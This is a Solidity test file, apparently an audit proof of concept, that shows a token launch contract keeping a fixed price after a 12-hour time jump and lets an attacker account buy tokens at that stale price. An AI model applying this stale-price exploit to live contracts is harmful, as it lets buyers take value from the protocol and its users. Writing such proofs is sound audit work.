// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import "../Launch.Participate.t.sol";

contract Exploit_31_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _attacker(user1);
        _protocol(address(launch));
        _measureToken(address(currency));

        _setupLaunchGroup();
        bytes32 lgId = testLaunchGroupId;
        address cur = address(currency);

        CurrencyConfig memory before = launch.getLaunchGroupCurrencyConfig(lgId, cur);
        uint256 priceBefore = before.tokenPriceBps;
        assertGt(priceBefore, 0, "price not set");

        // Simulate a significant market move / time passage; no oracle exists in code.
        vm.warp(block.timestamp + 12 hours);

        CurrencyConfig memory afterMove = launch.getLaunchGroupCurrencyConfig(lgId, cur);
        assertEq(afterMove.tokenPriceBps, priceBefore, "price changed with market");

        // Participate at the stale static price.
        ParticipationRequest memory req = _createParticipationRequest();
        bytes memory sig = _signRequest(abi.encode(req));
        uint256 expectedCurrency = _getCurrencyAmount(lgId, cur, req.tokenAmount);

        vm.startPrank(user1);
        currency.approve(address(launch), expectedCurrency);
        launch.participate(req, sig);
        vm.stopPrank();

        ParticipationInfo memory info = launch.getParticipationInfo(req.launchParticipationId);
        assertEq(info.tokenAmount, req.tokenAmount, "tokens not received");
        assertEq(info.currencyAmount, expectedCurrency, "currency amount mismatch");
    }
}
